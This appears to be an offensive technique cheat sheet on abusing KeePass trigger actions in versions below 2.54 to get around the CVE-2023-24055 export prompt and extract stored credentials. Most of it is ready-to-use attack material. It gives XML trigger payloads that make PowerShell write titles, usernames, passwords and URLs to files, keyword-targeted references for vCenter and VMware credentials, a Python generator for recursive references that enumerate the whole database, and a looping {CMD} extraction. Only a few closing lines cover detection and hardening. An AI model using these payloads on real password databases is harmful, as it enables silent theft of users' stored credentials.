# KeePass Trigger Abuse for Full Database Extraction

KeePass < 2.54: `Execute command line / URL` trigger action resolves placeholders (incl. `{REF:}` field references) w/o prompting — bypasses CVE-2023-24055 export master key prompt added in 2.53.1 (which only gates `Export active database` action). Recursive UUID exclusion patterns + `{CMD}` enable full database extraction w/o user interaction beyond unlock.

## Indicators

- KeePass 2.53.x (placeholder resolution in triggers restricted in 2.54)
- Write access to `KeePass.config.xml` (`%APPDATA%\KeePass\KeePass.config.xml` or `C:\Program Files\KeePass\KeePass.config.xml`)
- KeePass running w/ database unlocked by target user
- No enforced config (`KeePass.config.enforced.xml`) restricting trigger creation

---

## Variant 1: Single-Entry Export via Basic Trigger

```xml
<!-- Insert into <Configuration><Application><TriggerSystem><Triggers> -->
<Trigger>
  <Guid>LUhj5EaVp0iip+LdLbNYwQ==</Guid>
  <Name>Clipboard Export</Name>
  <Events>
    <Event>
      <TypeGuid>P35exipUTFiVRIX78m9W3A==</TypeGuid>  <!-- "App started and DB opened" -->
      <Parameters><Parameter>0</Parameter><Parameter /></Parameters>
    </Event>
  </Events>
  <Conditions />
  <Actions>
    <Action>
      <TypeGuid>2uX4OwcwTBOe7y66y27kxw==</TypeGuid>  <!-- "Execute command line / URL" -->
      <Parameters>
        <Parameter>PowerShell.exe</Parameter>
        <Parameter>-C "Add-Content $env:APPDATA'\export.txt' '{TITLE}:{USERNAME}:{PASSWORD}:{URL}';"</Parameter>
        <Parameter>False</Parameter>
        <Parameter>1</Parameter>
        <Parameter />
      </Parameters>
    </Action>
  </Actions>
</Trigger>
```

---

## Variant 2: Targeted Field References by Keyword

`{REF:<WantedField>@<SearchIn>:<SearchText>}` resolves fields from any entry matching search:
- `{REF:T@T:vcenter}` — title of first entry w/ title containing "vcenter"
- `{REF:U@T:vcenter}` — username; `{REF:P@T:vcenter}` — password

```xml
<Parameter>-C "Add-Content $env:APPDATA'\reference_export.txt' \"{REF:T@T:vmware}:{REF:U@T:vmware}:{REF:P@T:vmware}`n{REF:T@T:vsphere}:{REF:U@T:vsphere}:{REF:P@T:vsphere}`n{REF:T@T:vcenter}:{REF:U@T:vcenter}:{REF:P@T:vcenter}\";"</Parameter>
```

Unmatched refs output as literal strings (no error).

---

## Variant 3: Full Database Extraction via Recursive UUID References

UUID exclusion: `{REF:I@I:0 -{REF:I@I:0}}` returns second entry whose UUID contains "0", excluding first. Recursive nesting enumerates all entries deterministically.

- Seed "0" matches ~87% of entries per level
- Seeds "0"+"1"+"2" cover ~99.89% of all entries
- Max static nesting depth = 12; beyond that use `{CMD}` (Variant 4)

Reference pattern:
```
Entry 1: {REF:I@I:0}
Entry 2: {REF:I@I:0 -{REF:I@I:0}}
Entry 3: {REF:I@I:0 -{REF:I@I:0} -{REF:I@I:0 -{REF:I@I:0}}}
```

```xml
<Parameter>-C "Add-Content $env:APPDATA'\recursive_export.txt' \"{REF:I@I:0}:{REF:T@I:0}:{REF:U@I:0}:{REF:P@I:0}`n{REF:I@I:0 -{REF:I@I:0}}:{REF:T@I:0 -{REF:I@I:0}}:{REF:U@I:0 -{REF:I@I:0}}:{REF:P@I:0 -{REF:I@I:0}}\";"</Parameter>
```

**Payload generator (arbitrary depth):**
```python
def generate_ref(seed, depth):
    if depth == 0:
        return f"{{REF:I@I:{seed}}}"
    exclusions = ""
    for d in range(depth):
        exclusions += f" -{generate_ref(seed, d)}"
    return f"{{REF:I@I:{seed}{exclusions}}}"

def generate_extraction_payload(seeds=["0", "1", "2"], max_depth=20):
    lines = []
    for seed in seeds:
        for depth in range(max_depth):
            uuid_ref = generate_ref(seed, depth)
            title_ref = uuid_ref.replace("I@I", "T@I")
            user_ref = uuid_ref.replace("I@I", "U@I")
            pass_ref = uuid_ref.replace("I@I", "P@I")
            lines.append(f"{uuid_ref}:{title_ref}:{user_ref}:{pass_ref}")
    return lines
```

---

## Variant 4: Periodic Loop via {CMD} for Unlimited Extraction

```
{REF:I@I:0 {CMD:/PowerShell.exe -C "
  $eus='';
  foreach($line in gc $env:APPDATA'\extract.csv') {
    $eus+=' -'+$line.Split(',')[0];
  }
  echo $eus;
"/M=C,W:0,O:1,WS=H/}}
```

Two triggers: watcher (disables extract trigger if `extract.csv` exists) + extract (fires every 4s, builds exclusion list from file, resolves next UUID, appends CSV row, self-disables when exhausted).

---

## Validation

```cmd
dir "%ProgramFiles%\KeePass\KeePass.exe"  REM Vulnerable: < 2.54
dir "%APPDATA%\KeePass\KeePass.config.xml"
dir "%ProgramFiles%\KeePass\KeePass.config.xml"
type "%APPDATA%\KeePass\KeePass.config.xml" | findstr /i "TriggerSystem"
dir "%ProgramFiles%\KeePass\KeePass.config.enforced.xml"  REM Blocks technique if admin-only write

REM After unlock:
type "%APPDATA%\export.txt"
type "%APPDATA%\recursive_export.txt"
type "%APPDATA%\extract.csv"
REM Detect: PowerShell.exe spawned as child of KeePass.exe w/ Add-Content or UUID-pattern args
```

---

## Key Takeaways

- `Execute command line / URL` resolves all placeholders incl. `{REF:}` w/o prompting → bypasses CVE-2023-24055 export patch in 2.53.1–2.53.x
- Recursive UUID exclusion (`{REF:I@I:0 -{REF:I@I:0}}`) enables deterministic enumeration; seeds "0"+"1"+"2" = ~99.89% coverage
- 12-level nesting limit bypassed by `{CMD}` reading prior results from disk → arb database size
- KeePass 2.54 restricts placeholder resolution in trigger actions; `KeePass.config.enforced.xml` limits trigger deployment to privileged users
- At admin privilege (required for global config write), alternative extraction paths (DLL injection, malicious plugin) remain available
